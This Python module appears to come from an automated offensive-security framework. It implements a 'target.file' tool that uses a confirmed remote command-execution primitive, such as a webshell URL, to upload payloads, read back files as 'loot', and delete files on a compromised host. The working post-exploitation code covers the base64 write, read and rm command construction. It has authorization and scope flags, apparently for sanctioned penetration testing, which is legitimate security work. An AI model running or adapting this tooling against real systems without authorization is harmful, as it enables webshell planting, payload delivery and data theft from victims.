"""Structured target-side file operations through an execution primitive.

Used for relay/webshell/payload delivery and for reading target files without
guessing shell quoting.  Content is base64-transferred, size/hash verified, and
the full operation output is archived.
"""
from __future__ import annotations

import base64
import hashlib
import shlex
from typing import Any

from ..contracts import (
    ObservationSource,
    RetryPolicy,
    RiskLevel,
    ScopeCheck,
    SideEffectClass,
    ToolResult,
    ToolResultStatus,
    ToolSpec,
)
from ..timeutil import utc_now
from .base import BaseTool, ToolContext
from .target_command import run_primitive


_MAX_CONTENT = 1_048_576


def _absolute_path(value: Any) -> str:
    path = str(value or "").strip()
    if not path.startswith("/") or "\x00" in path or "\n" in path or "\r" in path:
        raise ValueError("path must be a single absolute target path")
    return path


def _message(action: str) -> dict[str, Any]:
    return {"target_file_action": action}


class TargetFileTool(BaseTool):
    def __init__(self) -> None:
        super().__init__(
            ToolSpec(
                tool_id="target.file",
                planning={
                    "purpose": "target-file-transfer",
                    "consumes": ["primitive", "loot"],
                    "produces": "loot",
                    "estimated_calls": 1,
                },
                version="1",
                description=(
                    "通过已确认的目标侧执行原语读写/上传/删除目标文件；内容用 "
                    "base64 传输并校验大小与 sha256，用于 relay/webshell/payload "
                    "投递和文件回读。路径必须是绝对路径。"
                ),
                input_schema={
                    "type": "object",
                    "additionalProperties": False,
                    "properties": {
                        "action": {
                            "type": "string",
                            "enum": ["read", "write", "stat", "remove"],
                        },
                        "url": {
                            "type": "string",
                            "minLength": 1,
                            "maxLength": 8192,
                            "description": "target-side execution primitive URL template containing {cmd}",
                        },
                        "path": {"type": "string", "minLength": 1, "maxLength": 4096},
                        "content": {"type": "string", "maxLength": _MAX_CONTENT},
                        "content_base64": {"type": "string", "maxLength": _MAX_CONTENT},
                        "source_artifact_id": {"type": "string"},
                        "max_bytes": {
                            "type": "integer",
                            "minimum": 1,
                            "maximum": _MAX_CONTENT,
                        },
                        "method": {"type": "string", "enum": ["GET", "POST"]},
                        "encoding": {"type": "string", "enum": ["url", "base64"]},
                        "body_template": {"type": "string", "maxLength": 8192},
                        "headers": {"type": "object"},
                        "cookies": {"type": "object"},
                        "verify_tls": {"type": "boolean"},
                        "timeout_seconds": {
                            "type": "number",
                            "minimum": 0.1,
                            "maximum": 120,
                        },
                    },
                    "required": ["action", "url", "path"],
                },
                output_schema={
                    "type": "object",
                    "properties": {
                        "preview": {"type": "string"},
                        "artifact_refs": {"type": "array"},
                        "size_bytes": {"type": "integer"},
                        "sha256": {"type": "string"},
                    },
                    "required": ["preview", "artifact_refs"],
                },
                risk_level=RiskLevel.HIGH,
                scope_tags=["authorized_target", "target_execution"],
                scope_check=ScopeCheck.HTTP_URL,
                evidence_class=ObservationSource.TARGET_DIRECT,
                default_timeout_seconds=60,
                max_output_bytes=2_097_152,
                max_preview_bytes=8192,
                side_effect_class=SideEffectClass.EXTERNAL,
                retry_policy=RetryPolicy(
                    retryable=False, max_retries=0, idempotency_required=True
                ),
                requires_authorization=True,
                sandbox_profile="network-scoped",
                contract_test_ref="tests/contracts/test_target_file_process.py",
            )
        )

    @staticmethod
    def _read_artifact(ctx: ToolContext, artifact_id: str, limit: int) -> bytes:
        return ctx.artifact_reader.read(str(artifact_id), 0, limit)

    def _content(self, args: dict[str, Any], ctx: ToolContext) -> bytes:
        max_bytes = int(args.get("max_bytes") or _MAX_CONTENT)
        if args.get("content_base64"):
            data = base64.b64decode(str(args["content_base64"]), validate=False)
        elif args.get("source_artifact_id"):
            data = self._read_artifact(
                ctx, str(args["source_artifact_id"]), max_bytes
            )
        elif args.get("content") is not None:
            data = str(args["content"]).encode("utf-8")
        else:
            raise ValueError(
                "write requires content, content_base64 or source_artifact_id"
            )
        if len(data) > max_bytes:
            raise ValueError(f"content exceeds max_bytes ({len(data)} > {max_bytes})")
        return data

    def execute(self, args: dict[str, Any], ctx: ToolContext) -> ToolResult:
        action_id = str(ctx.options.get("action_id", ""))
        if not ctx.options.get("enable_pivot"):
            return self._error(
                action_id,
                code="disabled",
                message="target.file is disabled; set enable_pivot=true",
                started_at=utc_now(),
            )
        try:
            path = _absolute_path(args.get("path"))
        except ValueError as exc:
            return self._error(
                action_id, code="invalid_arguments", message=str(exc),
                started_at=utc_now(),
            )
        action = str(args.get("action") or "")
        quoted = shlex.quote(path)
        if action == "write":
            try:
                data = self._content(args, ctx)
            except (ValueError, OSError) as exc:
                return self._error(
                    action_id, code="invalid_arguments", message=str(exc),
                    started_at=utc_now(),
                )
            encoded = base64.b64encode(data).decode()
            command = (
                f"umask 077; printf '%s' {shlex.quote(encoded)} | base64 -d > "
                f"{quoted}; echo WROTE; wc -c < {quoted}; sha256sum {quoted}"
            )
            expected_hash = hashlib.sha256(data).hexdigest()
            result, body = run_primitive(
                ctx, self.spec(), args, command,
                metadata={**_message(action), "path": path},
                frame_output=True,
            )
            if result.status != ToolResultStatus.OK:
                return result
            if "WROTE" not in body:
                return result.model_copy(update={
                    "status": ToolResultStatus.TOOL_ERROR,
                    "error_code": "write_failed",
                    "error_message": body[-1000:],
                })
            if expected_hash not in body:
                return result.model_copy(update={
                    "status": ToolResultStatus.TOOL_ERROR,
                    "error_code": "hash_mismatch",
                    "error_message": "target hash does not match uploaded content",
                })
            return result.model_copy(update={
                "preview": f"target.file wrote {len(data)} bytes to {path}",
                "metadata": {
                    **result.metadata,
                    "size_bytes": len(data),
                    "sha256": expected_hash,
                    "path": path,
                },
            })
        if action == "read":
            max_bytes = int(args.get("max_bytes") or _MAX_CONTENT)
            command = (
                f"wc -c < {quoted}; echo __DATA__; "
                f"head -c {max_bytes} {quoted} | base64 -w0; echo; echo __END__"
            )
            result, body = run_primitive(
                ctx, self.spec(), args, command,
                metadata={**_message(action), "path": path},
                frame_output=True,
            )
            if result.status != ToolResultStatus.OK:
                return result
            if "__DATA__" not in body or "__END__" not in body:
                return result.model_copy(update={
                    "status": ToolResultStatus.TOOL_ERROR,
                    "error_code": "read_failed",
                    "error_message": body[-1000:],
                })
            before, after = body.split("__DATA__", 1)
            encoded, _ = after.split("__END__", 1)
            try:
                data = base64.b64decode(encoded.strip(), validate=False)
            except ValueError as exc:
                return result.model_copy(update={
                    "status": ToolResultStatus.TOOL_ERROR,
                    "error_code": "decode_failed",
                    "error_message": str(exc),
                })
            ref = self._write_artifact(
                ctx, data, media_type="application/octet-stream",
                observation_source=ObservationSource.ARTIFACT,
                source_action_id=action_id or None,
                max_output_bytes=self.spec().max_output_bytes,
            )
            preview = data[:self.spec().max_preview_bytes].decode(
                "utf-8", "replace"
            )
            return result.model_copy(update={
                "preview": preview,
                "artifact_refs": [ref],
                "metadata": {
                    **result.metadata,
                    "size_bytes": len(data),
                    "sha256": hashlib.sha256(data).hexdigest(),
                    "path": path,
                },
            })
        if action == "stat":
            command = (
                f"ls -l {quoted} 2>&1; wc -c < {quoted} 2>/dev/null; "
                f"sha256sum {quoted} 2>/dev/null"
            )
            result, body = run_primitive(
                ctx, self.spec(), args, command,
                metadata={**_message(action), "path": path},
                frame_output=True,
            )
            if result.status != ToolResultStatus.OK:
                return result
            return result.model_copy(update={
                "preview": body[:2000],
                "metadata": {**result.metadata, "path": path},
            })
        if action == "remove":
            command = f"rm -f {quoted}; echo REMOVED"
            result, body = run_primitive(
                ctx, self.spec(), args, command,
                metadata={**_message(action), "path": path},
                frame_output=True,
            )
            if result.status != ToolResultStatus.OK:
                return result
            return result.model_copy(update={
                "preview": f"target.file removed {path}",
                "metadata": {**result.metadata, "path": path},
            })
        return self._error(
            action_id,
            code="invalid_action",
            message="action must be read, write, stat or remove",
            started_at=utc_now(),
        )
